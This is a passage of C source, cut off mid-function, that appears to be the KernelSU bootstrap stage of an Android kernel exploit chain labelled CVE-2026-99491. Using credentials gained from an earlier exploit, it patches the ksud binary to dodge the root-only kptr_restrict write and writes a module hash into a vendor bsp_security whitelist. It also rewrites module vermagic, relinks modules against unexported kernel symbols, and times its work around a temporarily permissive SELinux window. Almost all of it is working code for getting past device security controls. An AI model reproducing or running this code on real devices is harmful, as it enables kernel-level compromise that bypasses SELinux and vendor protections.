/*
 * ksu_boot.c — KernelSU bootstrap for the CVE-2026-99491 endgame.
 *
 * The caller runs with uid == euid == 0x000e0005, fsuid 0 and the patched
 * capability set while the parent's AVC grant holds the shell domain's
 * setenforce decision open.  The load is the official `ksud late-load`
 * path: the manager's ksud, staged in /data/local/tmp, extracts and loads
 * the KMI module embedded in its own binary and resolves symbols from
 * /proc/kallsyms.  The payload stages vrpatch/hdpatch and also extracts the
 * same KMI module into /data/local/tmp/ksu-embedded.ko, so it can relink and
 * load that image itself if ksud's kallsyms parse fails.  A
 * watchdog restores Enforcing as soon as the module appears (or on timeout).
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <elf.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>

#ifndef PR_CAP_AMBIENT
#define PR_CAP_AMBIENT 47
#endif
#ifndef PR_CAP_AMBIENT_RAISE
#define PR_CAP_AMBIENT_RAISE 2
#endif
#ifndef PR_GET_NO_NEW_PRIVS
#define PR_GET_NO_NEW_PRIVS 39
#endif
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <sys/xattr.h>
#include <time.h>
#include <unistd.h>
#include <zlib.h>

#include "ksu_boot.h"

#define KSU_WORKDIR      "/data/local/tmp"
/* ksuinit's kallsyms parser writes this sysctl unconditionally.  The
 * sysctl is root-owned 0644 and proc_sys_permission()/test_perm() grants
 * the write only to euid 0, while late-load runs with uid == euid ==
 * 0x000e0005 (vr.ko SIGKILLs a real uid 0 whose cred->user+0x50 does not
 * match).  Redirect the path constant to a world-writable file that
 * already holds "0": the parser finds kptr already cleared and never
 * needs the root-only write.  The exploit zeroes the real
 * kptr_restrict global with the SYN store, so /proc/kallsyms still
 * reports real addresses.  The replacement must keep the original
 * length -- the Rust &str length is an immediate in the caller. */
#define KSU_KPTR_PATH    "/proc/sys/kernel/kptr_restrict"
#define KSU_KPTR_CONF    "/data/local/tmp/kptr_restrict2"
_Static_assert(sizeof(KSU_KPTR_PATH) == sizeof(KSU_KPTR_CONF),
               "kptr path replacement must keep the string length");

/* The staged userspace loader: the KernelSU-family ksud, copied from the
 * installed manager APK. */
#define KSU_STAGED_LOADER KSU_WORKDIR "/ksud-late"

/* Plan X: the manager's ksud embeds its own kernelsu.ko (per KMI).  Pull it
 * out of the staged libksud.so so late-load can relink and load it from this
 * payload when ksud's /proc/kallsyms parse fails (OS7 restores kptr=2). */
#define KSU_EMBEDDED_KO KSU_WORKDIR "/ksu-embedded.ko"

static int read_int_file(const char *path)
{
    char b[32];
    int f = open(path, O_RDONLY);
    int n;

    if (f < 0)
        return -1;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

/* ---- SHA-256 ----------------------------------------------------------
 * Only used to seed hooks_defend's module whitelist.  Kept local because
 * linking OpenSSL into the payload is not an option and the guard wants
 * the raw 32-byte digest, not a hex string (write_hash takes exactly 32
 * bytes). */
#define KSU_ROR32(x, n) (((x) >> (n)) | ((x) << (32 - (n))))

struct ksu_sha256 {
    uint32_t h[8];
    uint64_t bits;
    unsigned char buf[64];
    size_t used;
};

static const uint32_t ksu_sha256_k[64] = {
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1,
    0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3,
    0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786,
    0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147,
    0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13,
    0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
    0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a,
    0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208,
    0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
};

static void ksu_sha256_block(struct ksu_sha256 *s, const unsigned char *p)
{
    uint32_t w[64], a, b, c, d, e, f, g, h, i;

    for (i = 0; i < 16; i++)
        w[i] = ((uint32_t)p[i * 4] << 24) | ((uint32_t)p[i * 4 + 1] << 16) |
               ((uint32_t)p[i * 4 + 2] << 8) | p[i * 4 + 3];
    for (i = 16; i < 64; i++) {
        uint32_t s0 = KSU_ROR32(w[i - 15], 7) ^ KSU_ROR32(w[i - 15], 18) ^
                      (w[i - 15] >> 3);
        uint32_t s1 = KSU_ROR32(w[i - 2], 17) ^ KSU_ROR32(w[i - 2], 19) ^
                      (w[i - 2] >> 10);

        w[i] = w[i - 16] + s0 + w[i - 7] + s1;
    }
    a = s->h[0]; b = s->h[1]; c = s->h[2]; d = s->h[3];
    e = s->h[4]; f = s->h[5]; g = s->h[6]; h = s->h[7];
    for (i = 0; i < 64; i++) {
        uint32_t s1 = KSU_ROR32(e, 6) ^ KSU_ROR32(e, 11) ^ KSU_ROR32(e, 25);
        uint32_t ch = (e & f) ^ (~e & g);
        uint32_t t1 = h + s1 + ch + ksu_sha256_k[i] + w[i];
        uint32_t s0 = KSU_ROR32(a, 2) ^ KSU_ROR32(a, 13) ^ KSU_ROR32(a, 22);
        uint32_t maj = (a & b) ^ (a & c) ^ (b & c);
        uint32_t t2 = s0 + maj;

        h = g; g = f; f = e; e = d + t1;
        d = c; c = b; b = a; a = t1 + t2;
    }
    s->h[0] += a; s->h[1] += b; s->h[2] += c; s->h[3] += d;
    s->h[4] += e; s->h[5] += f; s->h[6] += g; s->h[7] += h;
}

static void ksu_sha256_update(struct ksu_sha256 *s, const unsigned char *p,
                              size_t n)
{
    while (n > 0) {
        size_t take = 64 - s->used;

        if (take > n)
            take = n;
        memcpy(s->buf + s->used, p, take);
        s->used += take;
        p += take;
        n -= take;
        s->bits += (uint64_t)take * 8;
        if (s->used == 64) {
            ksu_sha256_block(s, s->buf);
            s->used = 0;
        }
    }
}

static void ksu_sha256_final(struct ksu_sha256 *s, unsigned char out[32])
{
    uint64_t bits = s->bits;
    unsigned char pad = 0x80;
    unsigned char tail[8];
    int i;

    ksu_sha256_update(s, &pad, 1);
    pad = 0;
    while (s->used != 56)
        ksu_sha256_update(s, &pad, 1);
    for (i = 0; i < 8; i++)
        tail[i] = (unsigned char)(bits >> (56 - i * 8));
    ksu_sha256_update(s, tail, 8);
    for (i = 0; i < 8; i++) {
        out[i * 4] = (unsigned char)(s->h[i] >> 24);
        out[i * 4 + 1] = (unsigned char)(s->h[i] >> 16);
        out[i * 4 + 2] = (unsigned char)(s->h[i] >> 8);
        out[i * 4 + 3] = (unsigned char)s->h[i];
    }
}

static int ksu_sha256_file(const char *path, unsigned char out[32])
{
    struct ksu_sha256 s = {
        .h = {0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a,
              0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19},
    };
    unsigned char buf[65536];
    int f = open(path, O_RDONLY);
    ssize_t n;

    if (f < 0)
        return -errno;
    while ((n = read(f, buf, sizeof(buf))) > 0)
        ksu_sha256_update(&s, buf, (size_t)n);
    close(f);
    if (n < 0)
        return -errno;
    ksu_sha256_final(&s, out);
    return 0;
}

const char *ksu_embedded_ko(void)
{
    return KSU_EMBEDDED_KO;
}

void ksu_bsp_release(const char *ko)
{
    unsigned char d[32];
    int f, rc;

    f = open("/sys/kernel/bsp_security/khs_num", O_WRONLY);
    if (f < 0) {
        printf("[bsp] khs_num open errno=%d\n", errno);
    } else {
        ssize_t w = write(f, "1", 1);
        int e = errno;

        close(f);
        printf("[bsp] khs_num=1 write=%zd errno=%d\n", w,
               w < 0 ? e : 0);
    }
    rc = ksu_sha256_file(ko, d);
    if (rc != 0) {
        printf("[bsp] write_hash skipped (%s: %d)\n", ko, rc);
        return;
    }
    f = open("/sys/kernel/bsp_security/write_hash", O_WRONLY);
    if (f < 0) {
        printf("[bsp] write_hash open errno=%d\n", errno);
        return;
    }
    {
        ssize_t w = write(f, d, 32);
        int e = errno;

        close(f);
        printf("[bsp] write_hash %02x%02x%02x%02x.. write=%zd errno=%d\n",
               d[0], d[1], d[2], d[3], w, w < 0 ? e : 0);
    }
}

/* Keep the log across a panic: stdout points at ksu.out.  The stream is
 * block-buffered when redirected to a file and the child ends with _exit(),
 * so fsync(2) alone silently dropped whole buffers of output; flush stdio
 * first. */
static void ksu_sync(void)
{
    (void)fflush(stdout);
    (void)fsync(STDOUT_FILENO);
}

/* True while the staged loader, or a fork of it, is still running.
 * ksud's CLI forks the real late-load worker (which inherits the
 * "ksud-late" comm from the staged binary) and exits at once, so
 * waitpid() on the exec'd process fires while the loader is still
 * parsing /proc/kallsyms.  Restoring Enforcing at that instant is
 * exactly what turns the loader's kallsyms read into EACCES.  Scan
 * /proc instead of relying on the child status. */
static int ksu_loader_alive(void)
{
    DIR *d = opendir("/proc");
    struct dirent *e;
    int alive = 0;

    if (!d)
        return 0;
    while ((e = readdir(d))) {
        char path[64], comm[64];
        int f;
        ssize_t n;

        if (e->d_name[0] < '0' || e->d_name[0] > '9')
            continue;
        if ((pid_t)atoi(e->d_name) == getpid())
            continue;
        snprintf(path, sizeof path, "/proc/%s/comm", e->d_name);
        f = open(path, O_RDONLY);
        if (f < 0)
            continue;
        n = read(f, comm, sizeof comm - 1);
        close(f);
        if (n <= 0)
            continue;
        comm[n] = 0;
        if (strstr(comm, "ksud-late")) {
            alive = 1;
            break;
        }
    }
    closedir(d);
    return alive;
}

/* True when /proc/modules already lists [name]; a second finit_module of
 * the same module would return EEXIST. */
static int ksu_module_present(const char *name)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[256];
    size_t n = strlen(name);
    int found = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof line, f)) {
        if (strncmp(line, name, n) == 0 && line[n] == ' ') {
            found = 1;
            break;
        }
    }
    fclose(f);
    return found;
}

static int write_text_file(const char *path, const char *s)
{
    int f = open(path, O_WRONLY);
    ssize_t n;

    if (f < 0)
        return -1;
    n = write(f, s, strlen(s));
    close(f);
    return n == (ssize_t)strlen(s) ? 0 : -1;
}

static int copy_file(const char *src, const char *dst, mode_t mode)
{
    char buf[65536];
    int in = open(src, O_RDONLY);
    int out;
    ssize_t n;

    if (in < 0)
        return -1;
    out = open(dst, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (out < 0) {
        close(in);
        return -1;
    }
    while ((n = read(in, buf, sizeof buf)) > 0) {
        char *p = buf;

        while (n > 0) {
            ssize_t w = write(out, p, (size_t)n);

            if (w <= 0) {
                close(in);
                close(out);
                return -1;
            }
            p += w;
            n -= w;
        }
    }
    close(in);
    close(out);
    if (n < 0)
        return -1;
    (void)chmod(dst, mode);
    return 0;
}

/* Fallback when pm is unusable from the current cred: locate the manager
 * APK directly under /data/app. */
static int find_manager_apk(const char *want, char *out, size_t cap)
{
    static const char *const pkgs[] = { "me.weishu.kernelsu" };
    DIR *app = opendir("/data/app");
    struct dirent *e;

    if (!app)
        return -1;
    while ((e = readdir(app))) {
        char base[512];
        DIR *d;
        struct dirent *c;

        if (e->d_name[0] == '.')
            continue;
        snprintf(base, sizeof base, "/data/app/%s", e->d_name);
        d = opendir(base);
        if (!d)
            continue;
        while ((c = readdir(d))) {
            size_t count = want ? 1 : sizeof(pkgs) / sizeof(pkgs[0]);

            for (size_t i = 0; i < count; i++) {
                const char *pkg = want ? want : pkgs[i];
                size_t n = strlen(pkg);
                char apk[600];

                if (strncmp(c->d_name, pkg, n) != 0 ||
                    (c->d_name[n] != '-' && c->d_name[n] != 0))
                    continue;
                snprintf(apk, sizeof apk, "%s/%s/base.apk", base,
                         c->d_name);
                if (access(apk, R_OK) == 0) {
                    snprintf(out, cap, "%s", apk);
                    closedir(d);
                    closedir(app);
                    return 0;
                }
            }
        }
        closedir(d);
    }
    closedir(app);
    return -1;
}

/* Resolve an installed package's base.apk through pm.  /data/app is
 * execute-only for the shell domain on some OEM builds (listing denied),
 * so the directory walk in find_manager_apk() cannot be relied on. */
static int pm_apk_path(const char *pkg, char *out, size_t cap)
{
    char cmd[256], line[768];
    FILE *f;

    if (!out || !cap)
        return -1;
    out[0] = 0;
    snprintf(cmd, sizeof cmd, "/system/bin/pm path %s 2>/dev/null", pkg);
    f = popen(cmd, "r");
    if (!f)
        return -1;
    while (fgets(line, sizeof line, f)) {
        char *p = strstr(line, "package:");

        if (p) {
            size_t n = strcspn(p + 8, "\r\n");

            if (n && n < cap) {
                memcpy(out, p + 8, n);
                out[n] = 0;
                break;
            }
        }
    }
    pclose(f);
    return out[0] ? 0 : -1;
}

/* Copy the installed manager's libksud.so where shell can exec it.  The
 * manager ships the kernelsu.ko that matches this device; late-load
 * reuses it, so no module needs to be bundled with the exploit. */
static int ksu_patch_ksud(const char *path)
{
    static const size_t len = sizeof(KSU_KPTR_PATH) - 1;
    struct stat st;
    unsigned char *m;
    size_t i, size;
    int f, hits = 0, already = 0;

    f = open(path, O_RDWR);
    if (f < 0)
        return -1;
    if (fstat(f, &st) != 0 || st.st_size <= (off_t)len) {
        close(f);
        return -1;
    }
    size = (size_t)st.st_size;
    m = mmap(NULL, size, PROT_READ | PROT_WRITE, MAP_SHARED, f, 0);
    if (m == MAP_FAILED) {
        close(f);
        return -1;
    }
    for (i = 0; i + len <= size; i++) {
        if (m[i] != (unsigned char)KSU_KPTR_PATH[0])
            continue;
        if (memcmp(m + i, KSU_KPTR_PATH, len) == 0) {
            memcpy(m + i, KSU_KPTR_CONF, len);
            hits++;
            i += len - 1;
        } else if (memcmp(m + i, KSU_KPTR_CONF, len) == 0) {
            already++;
            i += len - 1;
        }
    }
    (void)msync(m, size, MS_SYNC);
    munmap(m, size);
    close(f);
    printf("[ksu] loader kptr path patched hits=%d already=%d\n", hits,
           already);
    return (hits || already) ? 0 : -1;
}

/* Pre-create the sysctl stand-in 0666 so the post-exec ksud (uid
 * 0x000e0005, fsuid the same after execve) can open it for writing. */
static void ksu_kptr_conf(void)
{
    int f = open(KSU_KPTR_CONF, O_WRONLY | O_CREAT | O_TRUNC, 0666);

    if (f >= 0) {
        (void)!write(f, "0\n", 2);
        close(f);
    }
    (void)chmod(KSU_KPTR_CONF, 0666);
}

/* ---- kernelsu.ko vermagic pre-patch ----------------------------------
 * Manager ksud rewrites the vermagic itself, but on this module that
 * in-place rewrite corrupts the relocation table (the kernel then reports
 * "overflow in relocation type 275 val 48").  Rewrite .modinfo here
 * instead: only the section data changes, and the section header table
 * moves only when the new string is longer.
 *
 * The required string comes from the profile ("vermagic="), which carries
 * the vendor token that uname(2) does not expose ("vivo aarch64").  There
 * is no runtime probe: a profile without the key fails the load.
 */

static uint16_t ksu_le16(const unsigned char *p)
{
    return (uint16_t)(p[0] | (p[1] << 8));
}

static uint32_t ksu_le32(const unsigned char *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) |
           ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}

static uint64_t ksu_le64(const unsigned char *p)
{
    return (uint64_t)ksu_le32(p) | ((uint64_t)ksu_le32(p + 4) << 32);
}

static void ksu_st64(unsigned char *p, uint64_t v)
{
    int i;

    for (i = 0; i < 8; i++)
        p[i] = (unsigned char)(v >> (8 * i));
}

/* Locate an ELF64 section by name; returns its index, file offset and size. */
static int ksu_elf_section(const unsigned char *m, size_t size,
                           const char *want, size_t *index, size_t *off,
                           size_t *len)
{
    uint64_t shoff, stroff, strsize;
    uint16_t shentsize, shnum, shstrndx, i;
    const unsigned char *strh;

    if (size < 64 || memcmp(m, "\177ELF", 4) != 0 || m[4] != 2)
        return -1;
    shoff = ksu_le64(m + 40);
    shentsize = ksu_le16(m + 58);
    shnum = ksu_le16(m + 60);
    shstrndx = ksu_le16(m + 62);
    if (!shentsize || shentsize < 64 || !shnum || shstrndx >= shnum)
        return -1;
    if (shoff > size || (uint64_t)shnum * shentsize > size - shoff)
        return -1;
    strh = m + shoff + (uint64_t)shstrndx * shentsize;
    stroff = ksu_le64(strh + 24);
    strsize = ksu_le64(strh + 32);
    if (stroff > size || strsize > size - stroff)
        return -1;
    for (i = 0; i < shnum; i++) {
        const unsigned char *sh = m + shoff + (uint64_t)i * shentsize;
        uint32_t nameoff = ksu_le32(sh);
        uint64_t soff = ksu_le64(sh + 24), slen = ksu_le64(sh + 32);
        const char *nm;
        size_t max;

        if (nameoff >= strsize)
            continue;
        nm = (const char *)(m + stroff + nameoff);
        max = (size_t)(strsize - nameoff);
        if (strnlen(nm, max) >= max || strcmp(nm, want) != 0)
            continue;
        if (soff > size || slen > size - soff)
            return -1;
        *index = i;
        *off = (size_t)soff;
        *len = (size_t)slen;
        return 0;
    }
    return -1;
}

/* Offset/length of the value of "vermagic=" inside a .modinfo blob. */
static int ksu_modinfo_vermagic(const unsigned char *d, size_t size,
                                size_t *off, size_t *len)
{
    static const char key[] = "vermagic=";
    size_t pos = 0;

    while (pos < size) {
        size_t end = pos;

        while (end < size && d[end])
            end++;
        if (end - pos > sizeof(key) - 1 &&
            memcmp(d + pos, key, sizeof(key) - 1) == 0) {
            *off = pos + sizeof(key) - 1;
            *len = end - (pos + sizeof(key) - 1);
            return 0;
        }
        pos = end + 1;
    }
    return -1;
}

/* The vermagic comes from the profile only: it is a per-firmware constant
 * (release + a fixed tail), so neither the app nor the payload probes the
 * vendor modules any more.  A profile without the key is a hard error. */
static int ksu_read_kernel_vermagic(char *out, size_t cap)
{
    const char *pv = cve_cfg_vermagic();
    size_t n;

    if (!cap || !pv || !*pv)
        return -1;
    n = strlen(pv);
    if (n >= cap)
        return -1;
    memcpy(out, pv, n + 1);
    return 0;
}

/* Rewrite .modinfo vermagic inside a memory image.  *pimg may be replaced
 * (the grow path allocates and frees the old buffer).  Nothing touches the
 * filesystem: app-pushed modules are 0644 owned by shell, and this task
 * runs with fsuid 0 but no CAP_DAC_OVERRIDE, so open(O_WRONLY) is denied. */
static int ksu_patch_vermagic_mem(unsigned char **pimg, size_t *psize,
                                  char *used, size_t cap)
{
    unsigned char *img = *pimg, *out;
    size_t size = *psize, idx, moff, mlen, voff, vlen, wantlen, newlen;
    size_t shoff, shnum, shentsize, tabsize;
    size_t out_size;

    used[0] = 0;
    if (ksu_read_kernel_vermagic(used, cap) != 0)
        return -1;
    wantlen = strlen(used);
    if (ksu_elf_section(img, size, ".modinfo", &idx, &moff, &mlen) != 0 ||
        ksu_modinfo_vermagic(img + moff, mlen, &voff, &vlen) != 0)
        return -1;
    if (vlen == wantlen &&
        memcmp(img + moff + voff, used, wantlen) == 0)
        return 0;
    newlen = mlen - vlen + wantlen;
    shoff = ksu_le64(img + 40);
    shentsize = ksu_le16(img + 58);
    shnum = ksu_le16(img + 60);
    tabsize = (size_t)shnum * shentsize;
    if (!tabsize || shoff > size || tabsize > size - shoff)
        return -1;
    if (newlen <= mlen) {
        /* Same or shorter value: stay inside the section and NUL-pad. */
        memmove(img + moff + voff + wantlen, img + moff + voff + vlen,
                mlen - voff - vlen);
        memcpy(img + moff + voff, used, wantlen);
        if (newlen < mlen)
            memset(img + moff + newlen, 0, mlen - newlen);
        out = img;
        out_size = size;
    } else {
        size_t new_off = (size + 7) & ~(size_t)7;
        size_t new_shoff;

        out = malloc(new_off + newlen + 8 + tabsize);
        if (!out)
            return -1;
        memcpy(out, img, size);
        if (new_off > size)
            memset(out + size, 0, new_off - size);
        memcpy(out + new_off, img + moff, voff);
        memcpy(out + new_off + voff, used, wantlen);
        memcpy(out + new_off + voff + wantlen, img + moff + voff + vlen,
               mlen - voff - vlen);
        new_shoff = (new_off + newlen + 7) & ~(size_t)7;
        if (new_shoff > new_off + newlen)
            memset(out + new_off + newlen, 0,
                   new_shoff - (new_off + newlen));
        memcpy(out + new_shoff, img + shoff, tabsize);
        {
            unsigned char *ss = out + new_shoff + idx * shentsize;

            ksu_st64(ss + 24, new_off);
            ksu_st64(ss + 32, newlen);
        }
        ksu_st64(out + 40, new_shoff);
        free(img);
        out_size = new_shoff + tabsize;
    }
    *pimg = out;
    *psize = out_size;
    return 0;
}

/* Some managers (SukiSU Ultra) ship ksud under an obfuscated .so name.
 * Identify it by the Rust source-path string baked into ksud. */
static int ksu_is_ksud_lib(const char *path)
{
    static const char marker[] = "userspace/ksud/src/";
    struct stat st;
    unsigned char *m;
    int fd, hit;

    fd = open(path, O_RDONLY);
    if (fd < 0)
        return 0;
    if (fstat(fd, &st) != 0 || st.st_size < (512 << 10) ||
        st.st_size > (24 << 20)) {
        close(fd);
        return 0;
    }
    m = mmap(NULL, (size_t)st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
    close(fd);
    if (m == MAP_FAILED)
        return 0;
    hit = memmem(m, (size_t)st.st_size, marker, sizeof(marker) - 1) != NULL;
    munmap(m, (size_t)st.st_size);
    return hit;
}

static int ksu_find_ksud_lib(const char *dir, char *out, size_t cap)
{
    static const char *const subs[] = {"lib/arm64", "lib/arm64-v8a"};
    size_t s;

    for (s = 0; s < sizeof(subs) / sizeof(subs[0]); s++) {
        char base[800];
        DIR *d;
        struct dirent *e;

        snprintf(base, sizeof base, "%s/%s", dir, subs[s]);
        d = opendir(base);
        if (!d)
            continue;
        while ((e = readdir(d))) {
            size_t n = strlen(e->d_name);
            char path[1000];

            if (n < 4 || strcmp(e->d_name + n - 3, ".so") != 0)
                continue;
            snprintf(path, sizeof path, "%s/%s", base, e->d_name);
            if (ksu_is_ksud_lib(path)) {
                snprintf(out, cap, "%s", path);
                closedir(d);
                return 0;
            }
        }
        closedir(d);
    }
    return -1;
}

/* The app passes the package of the manager it selected.  Only package-name
 * characters are accepted because the value is interpolated into a shell
 * command inside pm_apk_path(). */
static int ksu_valid_pkg(const char *p)
{
    size_t n = 0;

    if (!p)
        return 0;
    for (; p[n]; n++) {
        char c = p[n];

        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '.' || c == '_'))
            return 0;
    }
    return n > 0 && n < 128;
}

int ksu_prepare_ksud(char *out, size_t cap)
{
    const char *env_pkg = getenv("CVE99491_MANAGER");
    const char *pkg = ksu_valid_pkg(env_pkg) ? env_pkg : "me.weishu.kernelsu";
    char apk[700] = "", lib[768];

    if (!out || !cap)
        return -1;
    out[0] = 0;
    ksu_kptr_conf();
    /* Use the manager the app selected; never fall back to another package. */
    if (pm_apk_path(pkg, apk, sizeof apk) != 0)
        apk[0] = 0;
    if (!apk[0] && find_manager_apk(pkg, apk, sizeof apk) != 0) {
        printf("[-] ksu: manager apk not found: %s\n", pkg);
        return -1;
    }
    printf("[ksu] manager=%s\n", pkg);
    {
        char dir[700];
        char *slash = strrchr(apk, '/');

        if (!slash)
            return -1;
        *slash = 0;
        snprintf(dir, sizeof dir, "%s", apk);
        /* vivo lays the JNI libs out as lib/arm64, AOSP uses lib/arm64-v8a. */
        snprintf(lib, sizeof lib, "%s/lib/arm64/libksud.so", dir);
        if (access(lib, R_OK) != 0)
            snprintf(lib, sizeof lib, "%s/lib/arm64-v8a/libksud.so", dir);
        if (access(lib, R_OK) != 0 &&
            ksu_find_ksud_lib(dir, lib, sizeof lib) != 0) {
            printf("[-] ksu: no ksud library in the manager apk\n");
            return -1;
        }
    }
    if (access(lib, R_OK) != 0) {
        printf("[-] ksu: no libksud.so for the installed manager\n");
        return -1;
    }
    snprintf(out, cap, "%s", KSU_STAGED_LOADER);
    /* A previous run staged this file with root-equivalent credentials: the
     * shell-side cleanup cannot unlink it (sticky /data/local/tmp), so drop it
     * here while the caller still holds the full capability set. */
    (void)unlink(out);
    if (copy_file(lib, out, 0755) != 0) {
        printf("[-] ksu: cannot copy %s\n", lib);
        return -1;
    }
    printf("[ksu] ksud staged: %s -> %s\n", lib, out);
    if (ksu_patch_ksud(out) != 0)
        printf("[!] ksu: ksud kptr patch missed\n");
    return 0;
}

/* Effective capability bits of the calling task, read from procfs.  Used
 * to prove that CAP_SYSLOG/CAP_SYS_MODULE survive into ksud (ksud parses
 * /proc/kallsyms with CAP_SYSLOG and finit_module(2) with CAP_SYS_MODULE). */
static unsigned long long cap_eff_now(void)
{
    char buf[4096];
    char *p;
    int fd, n;
    unsigned long long v = 0;

    fd = open("/proc/self/status", O_RDONLY);
    if (fd < 0)
        return 0;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;
    p = strstr(buf, "\nCapEff:\t");
    if (p)
        v = strtoull(p + 9, NULL, 16);
    return v;
}

/* Relink the optional vrpatch/hdpatch module: rewrite its undefined symbols
 * to absolute kallsyms addresses, then load it with finit_module.  The
 * kernel only resolves exported symbols, while the patch modules poke
 * unexported kernel internals; /proc/kallsyms still lists them and
 * kptr_restrict is already 0 when this stage runs.  The permissive window
 * covers a single syscall. */

#define KSU_RELINK_MAX_SYMS 512

static int ksu_drop_modversion(unsigned char *img, size_t len);

#ifndef __NR_memfd_create
#define __NR_memfd_create 279
#endif

struct ksu_relink_sym {
    const char *name;
    unsigned long long addr;
};

static int ksu_read_all(const char *path, unsigned char **out, size_t *outlen)
{
    struct stat st;
    unsigned char *buf;
    size_t got = 0;
    int fd;

    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    if (fstat(fd, &st) != 0 || st.st_size <= 0) {
        close(fd);
        return -1;
    }
    buf = malloc((size_t)st.st_size);
    if (!buf) {
        close(fd);
        return -1;
    }
    while (got < (size_t)st.st_size) {
        ssize_t n = read(fd, buf + got, (size_t)st.st_size - got);

        if (n <= 0) {
            free(buf);
            close(fd);
            return -1;
        }
        got += (size_t)n;
    }
    close(fd);
    *out = buf;
    *outlen = got;
    return 0;
}

/* Total file extent of the ELF image starting at m, bounded by size.  Uses
 * both program and section headers because stripped modules may carry only
 * one of them. */
static int ksu_elf_extent(const unsigned char *m, size_t size, size_t *extent)
{
    uint64_t phoff, shoff;
    uint16_t phentsize, phnum, shentsize, shnum;
    size_t end = 64, i;

    if (size < 64 || memcmp(m, "\177ELF", 4) != 0 || m[4] != 2 || m[5] != 1)
        return -1;
    if (ksu_le16(m + 18) != 183) /* EM_AARCH64 */
        return -1;
    phoff = ksu_le64(m + 32);
    shoff = ksu_le64(m + 40);
    phentsize = ksu_le16(m + 54);
    phnum = ksu_le16(m + 56);
    shentsize = ksu_le16(m + 58);
    shnum = ksu_le16(m + 60);
    if (phentsize >= 56 && phnum && phoff <= size &&
        (uint64_t)phnum * phentsize <= size - phoff) {
        for (i = 0; i < phnum; i++) {
            const unsigned char *ph = m + phoff + (uint64_t)i * phentsize;
            uint64_t o = ksu_le64(ph + 8), l = ksu_le64(ph + 32);

            if (o <= size && l <= size - o && o + l > end)
                end = (size_t)(o + l);
        }
    }
    if (shentsize >= 64 && shnum && shoff <= size &&
        (uint64_t)shnum * shentsize <= size - shoff) {
        for (i = 0; i < shnum; i++) {
            const unsigned char *sh = m + shoff + (uint64_t)i * shentsize;
            uint64_t o = ksu_le64(sh + 24), l = ksu_le64(sh + 32);

            if (ksu_le32(sh + 4) == SHT_NOBITS)
                continue;
            if (o <= size && l <= size - o && o + l > end)
                end = (size_t)(o + l);
        }
        if (shoff + (uint64_t)shnum * shentsize > end)
            end = (size_t)(shoff + (uint64_t)shnum * shentsize);
    }
    if (end > size)
        return -1;
    *extent = end;
    return 0;
}

static int ksu_embedded_vermagic(const unsigned char *p, size_t n,
                                 char *out, size_t cap)
{
    size_t idx, off, len, voff, vlen;

    if (ksu_elf_section(p, n, ".modinfo", &idx, &off, &len) != 0)
        return -1;
    if (ksu_modinfo_vermagic(p + off, len, &voff, &vlen) != 0)
        return -1;
    if (vlen >= cap)
        return -1;
    memcpy(out, p + off + voff, vlen);
    out[vlen] = 0;
    return 0;
}

/* rust-embed's "compression" feature stores every embedded file as a bare
 * DEFLATE stream (include_flate -> libflate), back to back in .rodata.  The
 * manager modules are therefore not ELFs inside libksud.so: they must be
 * inflated first. */
#define KSU_INFLATE_CAP (2u << 20)

static int ksu_write_file(const char *path, const void *data, size_t size)
{
    size_t done = 0;
    int fd;

    (void)unlink(path);
    fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) {
        printf("[-] x: create %s errno=%d (%s)\n", path, errno,
               strerror(errno));
        return -1;
    }
    while (done < size) {
        ssize_t n = write(fd, (const char *)data + done, size - done);

        if (n <= 0) {
            printf("[-] x: write %s errno=%d (%s)\n", path, errno,
                   strerror(errno));
            close(fd);
            return -1;
        }
        done += (size_t)n;
    }
    close(fd);
    return 0;
}

static int ksu_inflate_raw(const unsigned char *in, size_t in_len,
                           unsigned char *out, size_t out_cap,
                           size_t *out_len, size_t *consumed)
{
    z_stream zs;
    int zr;

    memset(&zs, 0, sizeof zs);
    if (inflateInit2(&zs, -15) != Z_OK)
        return -1;
    zs.next_in = (Bytef *)in;
    zs.avail_in = in_len > 0x40000000u ? 0x40000000u : (uInt)in_len;
    zs.next_out = out;
    zs.avail_out = out_cap > 0x40000000u ? 0x40000000u : (uInt)out_cap;
    zr = inflate(&zs, Z_FINISH);
    *out_len = out_cap - zs.avail_out;
